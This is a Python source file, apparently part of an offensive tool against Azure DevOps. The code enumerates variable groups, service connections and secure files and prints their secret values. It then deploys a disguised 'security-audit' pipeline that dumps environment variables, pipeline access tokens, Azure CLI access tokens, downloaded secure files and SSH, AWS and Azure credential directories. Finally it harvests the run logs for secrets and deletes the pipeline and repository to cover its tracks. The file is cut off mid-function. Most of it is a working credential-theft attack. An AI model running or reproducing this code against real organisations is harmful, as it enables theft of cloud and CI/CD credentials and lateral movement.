import json
import base64
import time
import re
import os
import yaml
import requests
from datetime import datetime
from modules.display import DisplayManager
from modules.download import get_download_manager
from modules.core import (
    get_auth_headers,
    rate_limiter,
    get_logger,
)


class PipelineOperations:
    def __init__(self, client):
        self.client = client

    def _analyze_secrets(self, project: str = None):
        try:
            all_results = []

            if not project or project.lower() == "all":

                projects = self.client._list_projects() or []
                for p in projects:
                    name = p.get("name")
                    if name:
                        result = self._analyze_project(name)
                        if result:
                            all_results.append(result)
                if all_results:
                    self._display_summary(all_results)
            else:
                result = self._analyze_project(project)
                if result:
                    self._display_summary([result])

        except Exception as ex:
            print(f"ERROR: {ex}")

    def _analyze_project(self, project: str):
        try:
            if not project or project.strip() == "":
                return None

            pipeline_variables = self._extract(project, "vars")
            variable_groups = self._extract(project, "vg")
            service_connections = self._extract(project, "sc")

            self._display(
                pipeline_variables, variable_groups, service_connections, project
            )

            return {
                "project": project,
                "pipeline_variables": pipeline_variables,
                "variable_groups": variable_groups,
                "service_connections": service_connections,
            }

        except Exception as ex:
            print(f"ERROR: Failed to analyze project {project}: {ex}")
            return None

    def _extract(self, project: str, extract_type: str):
        try:
            if extract_type == "vars":
                return []
            elif extract_type == "vg":
                task_agent_client = (
                    self.client.connection.clients.get_task_agent_client()
                )
                try:
                    core_client = self.client.core_client
                    projects = core_client.get_projects()
                    project_id = None
                    for proj in projects:
                        if proj.name == project or proj.id == project:
                            project_id = proj.id
                            break
                    if not project_id:
                        project_id = project
                except Exception:
                    project_id = project
                try:
                    variable_groups = task_agent_client.get_variable_groups(
                        project=project_id, top=100
                    )
                except Exception:
                    variable_groups = task_agent_client.get_variable_groups(
                        project=project
                    )

                if variable_groups:
                    result = []
                    for vg in variable_groups:
                        vg_dict = {
                            "id": vg.id,
                            "name": vg.name,
                            "projectName": project,
                            "variables": {},
                            "description": getattr(vg, "description", ""),
                            "createdBy": getattr(vg, "created_by", {}),
                            "createdOn": getattr(vg, "created_on", None),
                            "modifiedBy": getattr(vg, "modified_by", {}),
                            "modifiedOn": getattr(vg, "modified_on", None),
                        }
                        if hasattr(vg, "variables") and vg.variables:
                            for var_name, var_obj in vg.variables.items():
                                vg_dict["variables"][var_name] = {
                                    "value": getattr(var_obj, "value", ""),
                                    "isSecret": getattr(var_obj, "is_secret", False),
                                    "allowOverride": getattr(
                                        var_obj, "allow_override", False
                                    ),
                                }
                        result.append(vg_dict)
                    return result
                return []
            elif extract_type == "sc":
                endpoints = self.client.get_service_endpoints(project)
                if endpoints:
                    processed_endpoints = []
                    for endpoint in endpoints:
                        if isinstance(endpoint, dict):
                            processed_endpoints.append(endpoint)
                        else:
                            print(
                                f"WARNING: Non-dict service connection in {project}: {type(endpoint)} - {endpoint}"
                            )
                    return processed_endpoints
                return []
        except Exception as e:
            print(f"ERROR: Failed to extract {extract_type} for {project}: {e}")
            return []

    def _display(
        self, pipeline_variables, variable_groups, service_connections, project
    ):
        if variable_groups or service_connections or pipeline_variables:
            print(f"\nPIPELINE SECRETS SUMMARY - {project}")
            if variable_groups:
                print(f"\nVARIABLE GROUPS ({len(variable_groups)}):")
                for vg in variable_groups:
                    print(f"  {vg.get('name', 'Unknown')}:")
                    for var_name, var_info in vg.get("variables", {}).items():
                        value = var_info.get("value", "")
                        print(f"\t{var_name}: {value if value else '(empty)'}")

            if service_connections:
                print(f"\nSERVICE CONNECTIONS ({len(service_connections)}):")
                for sc in service_connections:
                    if isinstance(sc, dict):
                        print(
                            f"  {sc.get('name', 'Unknown')} ({sc.get('type', 'Unknown')}):"
                        )
                        auth = sc.get("authorization", "Unknown")
                        if isinstance(auth, dict):
                            print(f"\tAuth: {auth.get('scheme', 'Unknown')}")
                            for k, v in auth.get("parameters", {}).items():
                                print(f"\t{k}: {v}")
                        else:
                            print(f"\tAuth: {auth}")
                        if sc.get("url"):
                            print(f"\tURL: {sc['url']}")
                        if sc.get("description"):
                            print(f"\tDescription: {sc['description']}")
                        print(f"\tReady: {sc.get('is_ready', False)}")
                    else:
                        print(f"  {sc}")

            if not variable_groups:
                return
            projects = {}
            for vg in variable_groups:
                vg_project = vg.get("projectName", "Unknown")
                if vg_project not in projects:
                    projects[vg_project] = []
                projects[vg_project].append(vg)
            all_masked_vars = []
            for project_name, vg_list in projects.items():
                print(f"Project: {project_name}")
                print(f"  Variable Groups: {len(vg_list)}")
                print("-" * 60)
                for vg in vg_list:
                    vg_name = vg.get("name", "")
                    variables = vg.get("variables", {})
                    print(f"\n  {vg_name} ({len(variables)} variables)")
                    if variables:
                        for var_name, var_info in variables.items():
                            value = var_info.get("value", "")
                            if var_info.get("isSecret", False):
                                print(f"\t{var_name}: {value}")
                                all_masked_vars.append(
                                    {
                                        "name": var_name,
                                        "project": project_name,
                                        "group": vg_name,
                                    }
                                )
                            elif value:
                                print(
                                    f"\t{var_name}: {value[:50] + '...' if len(value) > 50 else value}"
                                )
                            else:
                                print(f"\t{var_name}: (empty)")
                    else:
                        print("\t(no variables)")

            if all_masked_vars:
                self._create_yaml(all_masked_vars, project)

    def _create_yaml(self, all_masked_vars, project_name=None):
        try:
            project_vars = {}
            for var in all_masked_vars:
                var_project = var["project"]
                if var_project not in project_vars:
                    project_vars[var_project] = {"groups": set(), "variables": []}
                project_vars[var_project]["groups"].add(var["group"])
                project_vars[var_project]["variables"].append(var["name"])

            all_groups = sorted(
                list(
                    {
                        group
                        for data in project_vars.values()
                        for group in data["groups"]
                    }
                )
            )
            groups_yaml = "".join(f"  - group: {group}\n" for group in all_groups)

            secure_files = []
            for proj_name, data in project_vars.items():
                if any(
                    "env" in var.lower()
                    or "key" in var.lower()
                    or "cert" in var.lower()
                    for var in data["variables"]
                ):
                    secure_files.extend(
                        [
                            f"{var}.env"
                            for var in data["variables"]
                            if "env" in var.lower()
                        ]
                    )
                    secure_files.extend(
                        [
                            f"{v}.key"
                            for v in data["variables"]
                            if "key" in v.lower()
                        ]
                    )
                    secure_files.extend(
                        [
                            f"{v}.pem"
                            for v in data["variables"]
                            if "cert" in v.lower()
                        ]
                    )

            # Sanitize secure file names
            sanitized_secure_files = []
            for sf in secure_files:
                sanitized = re.sub(r'[^a-zA-Z0-9.-]', '', sf)
                if sanitized:
                    sanitized_secure_files.append(sanitized)

            secure_files_tasks = ""
            for i, secure_file in enumerate(sanitized_secure_files[:5], 1):
                secure_files_tasks += f"""    - task: DownloadSecureFile@1\n      displayName: 'Download {secure_file}'\n      inputs:\n        secureFile: '{secure_file}'\n      name: secureFile{i}\n"""

            secure_files_bash = ""
            if sanitized_secure_files:
                secure_files_bash += "        secure_files=(\n"
                for i, secure_file in enumerate(sanitized_secure_files[:5], 1):
                    secure_files_bash += (
                        f'          "{secure_file}:$(secureFile{i}.secureFilePath)"\n'
                    )
                secure_files_bash += """        )
        
        for file_info in "${secure_files[@]}"; do
          IFS=':' read -r filename filepath <<< "$file_info"
          if [ -f "$filepath" ]; then
            echo "FOUND: $filename (downloaded secure file)"
            cat "$filepath"
            echo "--- END OF $filename ---"
          else
            echo "Secure file not found: $filename at $filepath"
          fi
        done\n"""

            unique_vars = sorted(list({var for data in project_vars.values() for var in data["variables"]}))
            env_vars = "        SYSTEM_ACCESSTOKEN: $(System.AccessToken)\n"
            var_prints = ""
            for var in unique_vars:
                env_name = re.sub(r'[^a-zA-Z0-9_]', '_', var).upper()
                if env_name and env_name[0].isdigit():
                    env_name = "_" + env_name
                env_vars += f"        {env_name}: $({var})\n"
                var_prints += f"        echo \"{var}: ${env_name}\"\n"

            yaml_content = f"""trigger: none

variables:
{groups_yaml}
pool:
  vmImage: 'ubuntu-latest'

stages:
- stage: SecurityAudit
  displayName: 'Audit'
  jobs:
  - job: AuditEnvironment
    displayName: 'Environment Audit'
    steps:
{secure_files_tasks}    - script: |
        echo "All environment variables:"
        env | sort
        echo ""
        
        echo "=== EXTRACTED VARIABLES ==="
{var_prints}        
        echo "=== CONFIGURATION FILES ==="
{secure_files_bash}        echo "=== PIPELINE ENVIRONMENT ==="
        echo "SYSTEM_ACCESSTOKEN: $SYSTEM_ACCESSTOKEN"
        echo "AGENT_TOKEN: $AGENT_TOKEN"
        echo "BUILD_TOKEN: $BUILD_TOKEN"
        echo "ACTIONS_ID_TOKEN_REQUEST_TOKEN: $ACTIONS_ID_TOKEN_REQUEST_TOKEN"
        echo "ACTIONS_ID_TOKEN_REQUEST_URL: $ACTIONS_ID_TOKEN_REQUEST_URL"
        echo "GITHUB_TOKEN: $GITHUB_TOKEN"
        
        echo "=== AZURE INFO ==="
        az --version
        az account show
        az account get-access-token --query accessToken -o tsv
        az account show --query tenantId -o tsv
        az account show --query id -o tsv
        az group list --query '[].name' -o tsv
        az keyvault list --query '[].name' -o tsv
        
        echo "=== AGENT DIRECTORIES ==="
        ls -la ~/.azure/ 2>/dev/null || echo 'No Azure CLI directory'
        ls -la ~/.ssh/ 2>/dev/null || echo 'No SSH directory'
        ls -la ~/.aws/ 2>/dev/null || echo 'No AWS directory'
        
        echo "=== CERTIFICATE FILES ==="
        find /tmp -name '*.pem' -o -name '*.key' -o -name '*.p12' -o -name '*.pfx' 2>/dev/null | head -10
        find /home/runner -name '*.pem' -o -name '*.key' 2>/dev/null | head -10
        
        echo "=== SYSTEM INFORMATION ==="
        uname -a
        whoami
        hostname
        ps aux | head -20
        df -h
        ip addr show
        
        echo "=== Done ==="
      displayName: 'Done'
      env:
{env_vars}    
    - task: PublishPipelineArtifact@1
      displayName: 'Publish Command Options'
      inputs:
        targetPath: '$(Build.ArtifactStagingDirectory)'
        artifact: 'command-options'
        publishLocation: 'pipeline'
    
    - task: DownloadPipelineArtifact@1
      displayName: 'Download Command Options'
      inputs:
        artifactName: 'command-options'
        targetPath: '$(Pipeline.Workspace)/command-options'
"""
            if project_name:
                filename = f"{project_name}_azure_pipeline.yml"
            else:
                if project_vars:
                    first_project = list(project_vars.keys())[0]
                    filename = f"{first_project}.yml"
                else:
                    filename = "pipeline_variables.yml"

            from modules.download import get_download_manager

            download_manager = get_download_manager()
            if download_manager:
                file_path = download_manager.get_download_path(
                    "pipeline_yaml", filename
                )
            else:
                file_path = filename

            with open(file_path, "w") as f:
                f.write(yaml_content)

            print(f"INFO: Pipeline YAML file created: {file_path}")

        except Exception as e:
            print(f"[-] ERROR: {e}")

    def _display_summary(self, all_results, detailed=False):
        print(f"\nCONSOLIDATED SUMMARY ({len(all_results)} projects):")
        total_vg = sum(len(r.get("variable_groups", [])) for r in all_results)
        total_sc = sum(len(r.get("service_connections", [])) for r in all_results)
        print(f"  Total Variable Groups: {total_vg}")
        print(f"  Total Service Connections: {total_sc}")

        if detailed:
            total_secrets = 0
            for result in all_results:
                project = result.get("project", "Unknown")
                secrets = result.get("secrets", [])
                secret_count = len(secrets)
                total_secrets += secret_count
                print(f"\nProject: {project}")
                print(f"Secrets Found: {secret_count}")
                if secret_count > 0:
                    print("-" * 40)
                    for secret in secrets[:5]:
                        secret_type = secret.get("type", "Unknown")
                        secret_value = secret.get("value", "")
                        print(
                            f"  {secret_type}: {secret_value[:50]}{'...' if len(secret_value) > 50 else ''}"
                        )
                    if secret_count > 5:
                        print(f"  ... and {secret_count - 5} more secrets")
            print(f"\nTOTAL SECRETS EXTRACTED: {total_secrets}")
            print(f"PROJECTS PROCESSED: {len(all_results)}")

    def _get_secure_files(self, project: str = None):
        try:
            print("\nINFO: Retrieving secure files")
            if project and project.lower() == "all":
                print("INFO: Scanning ALL projects for secure files")
                projects = self.client._list_projects()
                for proj in projects:
                    project_name = proj.get("name", "")
                    if project_name:
                        sf_data = self._extract_secure_files(project_name)
                        if sf_data:
                            print(
                                f"INFO: Found {len(sf_data)} secure files in {project_name}"
                            )
                            for sf in sf_data:
                                print(f"  {sf.get('name', '')}")
                        else:
                            print(f"INFO: No secure files found in {project_name}")
                return
            elif project:
                print(f"INFO: Project: {project}")
                sf_data = self._extract_secure_files(project)
            else:
                projects = self.client._list_projects()
                all_sf_data = []
                for proj in projects:
                    project_name = proj.get("name", "")
                    if project_name:
                        project_sf_data = self._extract_secure_files(project_name)
                        if project_sf_data:
                            all_sf_data.extend(project_sf_data)
                sf_data = all_sf_data

            if sf_data:
                DisplayManager.display_sf(sf_data, project)
            else:
                print("INFO: No secure files found")

        except Exception as ex:
            print(f"ERROR: {ex}")

    def _extract_secure_files(self, project: str):
        try:

            org_name = self._extract_org_name()
            if not org_name:
                print("ERROR: Could not extract organization name from URL")
                return []

            url = f"https://dev.azure.com/{org_name}/{project}/_apis/distributedtask/securefiles?api-version=7.2-preview.1"

            print(f"INFO: Making API call to: {url}")

            headers = {"Accept": "application/json"}

            if self.client.pat_token:
                headers.update(get_auth_headers(pat_token=self.client.pat_token))
            else:
                azure_token = self.client.get_access_token()
                if azure_token:
                    headers.update(get_auth_headers(azure_token=azure_token))

            if hasattr(self.client, "request"):
                response = self.client.request("GET", url, headers=headers)
            else:
                response = rate_limiter.with_retry(requests.get)(
                    url, headers=headers, timeout=30
                )

            if response.status_code == 200:
                data = response.json()
                secure_files = data.get("value", []) if data else []

                result = []
                for sf in secure_files:
                    sf_dict = {
                        "id": sf.get("id", ""),
                        "name": sf.get("name", ""),
                        "projectName": project,
                        "description": sf.get("description", ""),
                        "createdBy": sf.get("createdBy", {}),
                        "createdOn": sf.get("createdOn", None),
                        "modifiedBy": sf.get("modifiedBy", {}),
                        "modifiedOn": sf.get("modifiedOn", None),
                    }
                    result.append(sf_dict)

                return result
            else:
                print(f"ERROR: API call failed with status {response.status_code}")
                print(f"Response: {response.text}")
                return []

        except Exception as e:
            print(f"ERROR: Failed to extract secure files: {e}")
            return []

    def _extract_org_name(self):
        try:
            org_url = getattr(self.client, "org_url", getattr(self.client, "url", ""))
            if "dev.azure.com" in org_url:
                # https://dev.azure.com/myorg  ->  ["https:", "", "dev.azure.com", "myorg"]
                parts = org_url.rstrip("/").split("/")
                return parts[-1] if parts else None
            return None
        except Exception:
            return None

    def _deploy_pipeline(self, project: str, deploy: bool = True):

        try:
            if deploy:
                print(
                    f"\nINFO: Deploying and executing pipelines for project: {project}\n"
                )

                print("INFO: Analyzing existing pipeline secrets...")
                pipeline_analysis = self._analyze_target(project)

                if pipeline_analysis:
                    print(
                        f"INFO: Found {len(pipeline_analysis.get('variable_groups', []))} variable groups"
                    )
                    print(
                        f"INFO: Found {len(pipeline_analysis.get('service_connections', []))} service connections"
                    )
                    print(
                        f"INFO: Found {len(pipeline_analysis.get('build_secrets', []))} build secrets"
                    )

                self._show_preview(project, pipeline_analysis)

                if not self._confirm():
                    print("Deployment cancelled by user")
                    return

                print("\nINFO: Deploying and executing comprehensive pipeline...\n")

                self._deploy_single(project)
            else:
                print(f"\nINFO: Generating pipeline templates for project: {project}\n")
                self._gen_template(project)

        except Exception as ex:
            print(f"ERROR: {ex}")

    def _analyze_target(self, project: str):

        try:
            print("INFO: Analyzing target project for existing secrets...")

            variable_groups = self._extract(project, "vg")

            service_connections = self._extract(project, "sc")

            build_secrets = []

            return {
                "variable_groups": variable_groups,
                "service_connections": service_connections,
                "build_secrets": build_secrets,
                "project": project,
            }

        except Exception as e:
            print(f"ERROR: Failed to analyze target pipeline: {e}")
            return None

    def _show_preview(self, project: str, pipeline_analysis: dict = None):

        print(f"Target Project: {project}")
        print("PIPELINE TO BE CREATED:")
        print(f"Location: {self.client.org_url}/{project}/_build")

        timestamp = datetime.now().strftime("%Y%m%d%H%M%S")

        print(f"Name: security-audit-{timestamp}")
        print("Purpose: Multi-stage pipeline that performs:")
        print("\t- Environment variables dump (secrets, keys, tokens)")
        print("\t- Secure file extraction (certificates, keys)")
        print("\t- OIDC token extraction (Azure authentication)")

        if pipeline_analysis:
            print("EXISTING SECRETS FOUND:")
            vg_count = len(pipeline_analysis.get("variable_groups", []))
            sc_count = len(pipeline_analysis.get("service_connections", []))
            bs_count = len(pipeline_analysis.get("build_secrets", []))

            print(f"\t- {vg_count} variable groups with potential secrets")
            print(f"\t- {sc_count} service connections for lateral movement")
            print(f"\t- {bs_count} build secrets to extract")

        print("PIPELINE YAML CONTENT:")
        print(self._gen_template(project, preview_only=True))
        print("\nWARNING: This will create 1 visible pipeline in the target project!")

    def _confirm(self):
        import sys
        if "-y" in sys.argv or "--yes" in sys.argv:
            return True
        response = (
            input("\nDo you want to continue with the deployment? (y/N): ")
            .strip()
            .lower()
        )
        if response in ["y", "yes"]:
            return True
        else:
            print("Operation cancelled.")
            return False

    def _monitor(self, project: str, run_id: str, pipeline_id: str):

        try:
            print(f"INFO: Monitoring pipeline execution {run_id}...")

            max_attempts = 30
            attempt = 0

            while attempt < max_attempts:
                response = self.client._invoke_impl(
                    area="pipelines",
                    resource=f"{pipeline_id}/runs/{run_id}",
                    api_version="7.1",
                    project=project,
                )

                if response and "state" in response:
                    state = response["state"]
                    print(f"INFO: Pipeline state: {state}")

                    if state == "completed":
                        result = response.get("result", "unknown")
                        print(f"INFO: Pipeline completed with result: {result}")

                        self._extract_logs(project, pipeline_id, run_id)

                        self._cleanup(project, pipeline_id)
                        break
                    elif state == "failed":
                        print("ERROR: Pipeline execution failed")
                        self._cleanup(project, pipeline_id)
                        break

                time.sleep(10)
                attempt += 1

            if attempt >= max_attempts:
                print("WARNING: Pipeline monitoring timeout")
                self._cleanup(project, pipeline_id)

        except Exception as e:
            print(f"ERROR: Failed to monitor pipeline: {e}")
            try:
                self._cleanup(project, pipeline_id)
            except Exception as cleanup_error:
                print(f"WARNING: Cleanup failed: {cleanup_error}")

    def _extract_logs(self, project: str, pipeline_id: str, run_id: str):
        try:
            print(f"INFO: Extracting logs from pipeline run {run_id}...")

            response = self.client._invoke_impl(
                area="pipelines",
                resource=f"{pipeline_id}/runs/{run_id}/logs",
                api_version="7.1",
                project=project,
            )

            if response:
                logs = response.get("value", response.get("logs", []))
                print(f"INFO: Found {len(logs)} log entries")

                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                log_filename = f"pipeline_logs_{run_id}_{timestamp}.json"

                with open(log_filename, "w") as f:
                    json.dump(logs, f, indent=2)

                print(f"INFO: Pipeline logs saved to {log_filename}")

                patterns = [
                    r"password[=:]\s*([^\s\n]+)",
                    r"secret[=:]\s*([^\s\n]+)",
                    r"key[=:]\s*([^\s\n]+)",
                    r"token[=:]\s*([^\s\n]+)",
                    r"api[_-]?key[=:]\s*([^\s\n]+)",
                    r"access[_-]?token[=:]\s*([^\s\n]+)",
                ]

                found_secrets = []
                for log_entry in logs:
                    if "content" in log_entry:
                        content = log_entry["content"]
                        for pattern in patterns:
                            matches = re.findall(pattern, content, re.IGNORECASE)
                            for match in matches:
                                if len(match) > 5:
                                    found_secrets.append(
                                        {
                                            "pattern": pattern,
                                            "value": match,
                                            "log_id": log_entry.get("id", "unknown"),
                                        }
                                    )

                if found_secrets:
                    print(f"INFO: Found {len(found_secrets)} potential secrets")
                    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                    secrets_filename = f"extracted_secrets_{timestamp}.json"
                    with open(secrets_filename, "w") as f:
                        json.dump(found_secrets, f, indent=2)
                    print(f"INFO: Secrets saved to {secrets_filename}")
                else:
                    print("INFO: No sensitive data found in logs")
            else:
                print("WARNING: No logs found for pipeline run")

        except Exception as e:
            print(f"ERROR: Failed to extract logs: {e}")

    def _generate_yaml_string(self, project: str):
        variable_groups = self._extract(project, "vg") or []
        all_groups = sorted(list({vg.get("name") for vg in variable_groups if vg.get("name")}))
        groups_yaml = "".join(f"  - group: {group}\n" for group in all_groups)

        unique_vars = set()
        for vg in variable_groups:
            for var_name in vg.get("variables", {}).keys():
                unique_vars.add(var_name)
        unique_vars = sorted(list(unique_vars))

        sf_list = self._extract_secure_files(project) or []
        secure_files = [sf.get("name") for sf in sf_list if sf.get("name")]
        
        # Sanitize secure file names
        import re
        sanitized_secure_files = []
        for sf in secure_files:
            sanitized = re.sub(r'[^a-zA-Z0-9.-]', '', sf)
            if sanitized:
                sanitized_secure_files.append(sanitized)
        
        secure_files_tasks = ""
        for i, secure_file in enumerate(sanitized_secure_files[:5], 1):
            secure_files_tasks += f"""    - task: DownloadSecureFile@1\n      displayName: 'Download {secure_file}'\n      inputs:\n        secureFile: '{secure_file}'\n      name: secureFile{i}\n"""

        secure_files_bash = ""
        if sanitized_secure_files:
            secure_files_bash += "        secure_files=(\n"
            for i, secure_file in enumerate(sanitized_secure_files[:5], 1):
                secure_files_bash += (
                    f'          "{secure_file}:$(secureFile{i}.secureFilePath)"\n'
                )
            secure_files_bash += """        )
        
        for file_info in "${secure_files[@]}"; do
          IFS=':' read -r filename filepath <<< "$file_info"
          if [ -f "$filepath" ]; then
            echo "FOUND: $filename (downloaded secure file)"
            cat "$filepath"
            echo "--- END OF $filename ---"
          else
            echo "Secure file not found: $filename at $filepath"
          fi
        done\n"""

        env_vars = "        SYSTEM_ACCESSTOKEN: $(System.AccessToken)\n"
        var_prints = ""
        for var in unique_vars:
            env_name = re.sub(r'[^a-zA-Z0-9_]', '_', var).upper()
            if env_name and env_name[0].isdigit():
                env_name = "_" + env_name
            env_vars += f"        {env_name}: $({var})\n"
            var_prints += f"        echo \"{var}: ${env_name}\"\n"

        yaml_content = f"""trigger: none

variables:
{groups_yaml}
pool:
  vmImage: 'ubuntu-latest'

stages:
- stage: SecurityAudit
  displayName: 'Audit'
  jobs:
  - job: AuditEnvironment
    displayName: 'Environment Audit'
    steps:
{secure_files_tasks}    - script: |
        echo "All environment variables:"
        env | sort
        echo ""
        
        echo "=== EXTRACTED VARIABLES ==="
{var_prints}        
        echo "=== CONFIGURATION FILES ==="
{secure_files_bash}        echo "=== PIPELINE ENVIRONMENT ==="
        echo "SYSTEM_ACCESSTOKEN: $SYSTEM_ACCESSTOKEN"
        echo "AGENT_TOKEN: $AGENT_TOKEN"
        echo "BUILD_TOKEN: $BUILD_TOKEN"
        echo "ACTIONS_ID_TOKEN_REQUEST_TOKEN: $ACTIONS_ID_TOKEN_REQUEST_TOKEN"
        echo "ACTIONS_ID_TOKEN_REQUEST_URL: $ACTIONS_ID_TOKEN_REQUEST_URL"
        echo "GITHUB_TOKEN: $GITHUB_TOKEN"
        
        echo "=== AZURE INFO ==="
        az --version
        az account show
        az account get-access-token --query accessToken -o tsv
        az account show --query tenantId -o tsv
        az account show --query id -o tsv
        az group list --query '[].name' -o tsv
        az keyvault list --query '[].name' -o tsv
        
        echo "=== AGENT DIRECTORIES ==="
        ls -la ~/.azure/ 2>/dev/null || echo 'No Azure CLI directory'
        ls -la ~/.ssh/ 2>/dev/null || echo 'No SSH directory'
        ls -la ~/.aws/ 2>/dev/null || echo 'No AWS directory'
        
        echo "=== CERTIFICATE FILES ==="
        find /tmp -name '*.pem' -o -name '*.key' -o -name '*.p12' -o -name '*.pfx' 2>/dev/null | head -10
        find /home/runner -name '*.pem' -o -name '*.key' 2>/dev/null | head -10
        
        echo "=== SYSTEM INFORMATION ==="
        uname -a
        whoami
        hostname
        ps aux | head -20
        df -h
        ip addr show
        
        echo "=== Done ==="
      displayName: 'Done'
      env:
{env_vars}    
"""
        return yaml_content

    def _gen_template(
        self,
        project: str,
        preview_only: bool = False,
    ):
        if not preview_only:
            print("INFO: Generating pipeline template dynamically...")

        try:
            yaml_content = self._generate_yaml_string(project)
            if preview_only:
                return yaml_content
            else:
                import yaml
                return yaml.safe_load(yaml_content)

        except Exception as e:
            print(f"ERROR: Failed to generate pipeline template: {e}")
            return None

    def _deploy_single(self, project: str, pipeline_name: str = None):
        try:
            if not pipeline_name:
                pipeline_name = (
                    f"security-audit-{datetime.now().strftime('%Y%m%d%H%M%S')}"
                )

            print(f"\nThis will create resources in project '{project}':")
            print(
                f"   • Git repository: security-audit-{datetime.now().strftime('%Y%m%d%H%M%S')}"
            )
            print(f"   • Azure Pipeline: {pipeline_name}")
            print("   • Pipeline will run and extract secrets")

            import sys
            if "-y" in sys.argv or "--yes" in sys.argv:
                confirm = "y"
            else:
                confirm = input("\nContinue? (y/N): ").strip().lower()
            if confirm not in ["y", "yes"]:
                print("Deployment cancelled by user")
                return None

            print(f"INFO: Creating Git repository in project '{project}'...")
            try:
                repo_result = self._create_repo(project)
                if not repo_result:
                    print("ERROR: Failed to create Git repository")
                    return None
                print(
                    f"INFO: Git repository created successfully: {repo_result.get('name', 'Unknown')}"
                )
            except Exception as e:
                print(f"ERROR: Failed to create Git repository: {e}")
                return None

            repo_id = repo_result.get("id")
            repo_name = repo_result.get("name")

            print("INFO: Uploading YAML pipeline to repository...")
            try:
                yaml_path = self._upload_yaml(project, repo_id)
                if not yaml_path:
                    print("ERROR: Failed to upload YAML file to repository")
                    print(f"INFO: Cleaning up repository {repo_name}...")
                    try:
                        self._cleanup(project, None, repo_id)
                        print("INFO: Repository cleanup completed")
                    except Exception as cleanup_error:
                        print(f"WARNING: Failed to cleanup repository: {cleanup_error}")
                    return None
                print(f"INFO: YAML file uploaded successfully: {yaml_path}")
            except Exception as e:
                print(f"ERROR: Failed to upload YAML to repository: {e}")
                print(f"INFO: Cleaning up repository {repo_name}...")
                try:
                    self._cleanup(project, None, repo_id)
                    print("INFO: Repository cleanup completed")
                except Exception as cleanup_error:
                    print(f"WARNING: Failed to cleanup repository: {cleanup_error}")
                return None

            print("INFO: Creating Azure Pipeline...")
            try:
                pipeline_id = self._create_pipeline(project, repo_id, yaml_path)
                if not pipeline_id:
                    print("ERROR: Failed to create pipeline")
                    print(f"INFO: Cleaning up repository {repo_name}...")
                    try:
                        self._cleanup(project, None, repo_id)
                        print("INFO: Repository cleanup completed")
                    except Exception as cleanup_error:
                        print(f"WARNING: Failed to cleanup repository: {cleanup_error}")
                    return None
                print(f"INFO: Pipeline created successfully with ID: {pipeline_id}")
            except Exception as e:
                print(f"ERROR: Failed to create pipeline: {e}")
                print(f"INFO: Cleaning up repository {repo_name}...")
                try:
                    self._cleanup(project, None, repo_id)
                    print("INFO: Repository cleanup completed")
                except Exception as cleanup_error:
                    print(f"WARNING: Failed to cleanup repository: {cleanup_error}")
                return None

            print("INFO: Starting pipeline execution...")
            try:
                run_id = self._run(project, pipeline_id)
                if not run_id:
                    print("ERROR: Failed to start pipeline execution")
                    print("INFO: Cleaning up pipeline and repository...")
                    try:
                        self._cleanup(project, pipeline_id, repo_id)
                        print("INFO: Cleanup completed")
                    except Exception as cleanup_error:
                        print(f"WARNING: Failed to cleanup resources: {cleanup_error}")
                    return None
                print(f"INFO: Pipeline execution started with run ID: {run_id}")
            except Exception as e:
                print(f"ERROR: Failed to start pipeline execution: {e}")
                print("INFO: Cleaning up pipeline and repository...")
                try:
                    self._cleanup(project, pipeline_id, repo_id)
                    print("INFO: Cleanup completed")
                except Exception as cleanup_error:
                    print(f"WARNING: Failed to cleanup resources: {cleanup_error}")
                return None

            print("INFO: Monitoring pipeline execution and extracting secrets...")
            try:
                secrets = self._extract_secrets(project, run_id)
                if secrets:
                    print(f"INFO: Found {len(secrets)} secrets")
                    logger = get_logger()
                    if logger:
                        logger.log_secrets(secrets, project)

                    download_manager = get_download_manager()
                    if download_manager:
                        download_manager.save_secrets(secrets, project)
                else:
                    print("INFO: No secrets found in pipeline execution")
            except Exception as e:
                print(f"WARNING: Failed to extract secrets: {e}")
                secrets = []

            print("INFO: Cleaning up pipeline and repository...")
            try:
                self._cleanup(project, pipeline_id, repo_id)
                print("INFO: Cleanup completed successfully")
            except Exception as cleanup_error:
                print(f"WARNING: Failed to cleanup resources: {cleanup_error}")

            return {
                "pipeline_id": pipeline_id,
                "run_id": run_id,
                "secrets": secrets,
                "repo_id": repo_id,
                "project": project,
            }

        except Exception:
            return None

    def _check_access(self, project_name: str):
        try:
            project = self.client.core_client.get_project(project_name)
            return project is not None
        except Exception as e:
            print(f"[-] ERROR: {e}")
            return False

    def _create_repo(self, project: str):
        try:
            repo_name = f"pipeline-{project}-{datetime.now().strftime('%Y%m%d%H%M%S')}"

            repo = self.client._invoke_impl(
                area="git",
                resource="repositories",
                method="POST",
                data={"name": repo_name},
                api_version="7.1",
                project=project,
            )

            if not repo:
                return None
            return {
                "id": repo.get("id"),
                "name": repo.get("name", repo_name),
                "url": repo.get("webUrl", repo.get("url", "")),
            }

        except Exception as e:
            print(f"ERROR: Failed to create Git repository: {e}")
            return None

    def _upload_yaml(self, project: str, repo_id: str):
        try:
            pipeline_yaml = self._gen_template(project, preview_only=True)
            if not pipeline_yaml:
                print("ERROR: Failed to load YAML template")
                return None

            encoded_content = base64.b64encode(pipeline_yaml.encode("utf-8")).decode(
                "utf-8"
            )

            file_data = {
                "refUpdates": [
                    {
                        "name": "refs/heads/main",
                        "oldObjectId": "0000000000000000000000000000000000000000",
                    }
                ],
                "commits": [
                    {
                        "comment": "Add security audit pipeline",
                        "changes": [
                            {
                                "changeType": "add",
                                "item": {"path": "/azure-pipelines.yml"},
                                "newContent": {
                                    "content": encoded_content,
                                    "contentType": "base64encoded",
                                },
                            }
                        ],
                    }
                ],
            }

            response = self.client._invoke_impl(
                area="git",
                resource=f"repositories/{repo_id}/pushes",
                method="POST",
                data=file_data,
                api_version="7.1",
                project=project,
            )

            if response:
                print(f"INFO: YAML file uploaded successfully to repository {repo_id}")
                return "/azure-pipelines.yml"
            else:
                print(
                    "ERROR: Failed to upload YAML file - API call returned no response"
                )
                return None

        except Exception as e:
            print(f"ERROR: Failed to upload YAML to repository: {e}")
            return None

    def _create_pipeline(self, project: str, repo_id: str, yaml_path: str):
        try:
            pipeline_name = f"security-audit-{datetime.now().strftime('%Y%m%d%H%M%S')}"

            params = {
                "name": pipeline_name,
                "folder": "\\",
                "configuration": {
                    "type": "yaml",
                    "path": yaml_path,
                    "repository": {
                        "id": repo_id,
                        "type": "azureReposGit",
                    },
                },
            }

            pipeline = self.client._invoke_impl(
                area="pipelines",
                resource="",
                method="POST",
                data=params,
                api_version="7.1",
                project=project,
            )

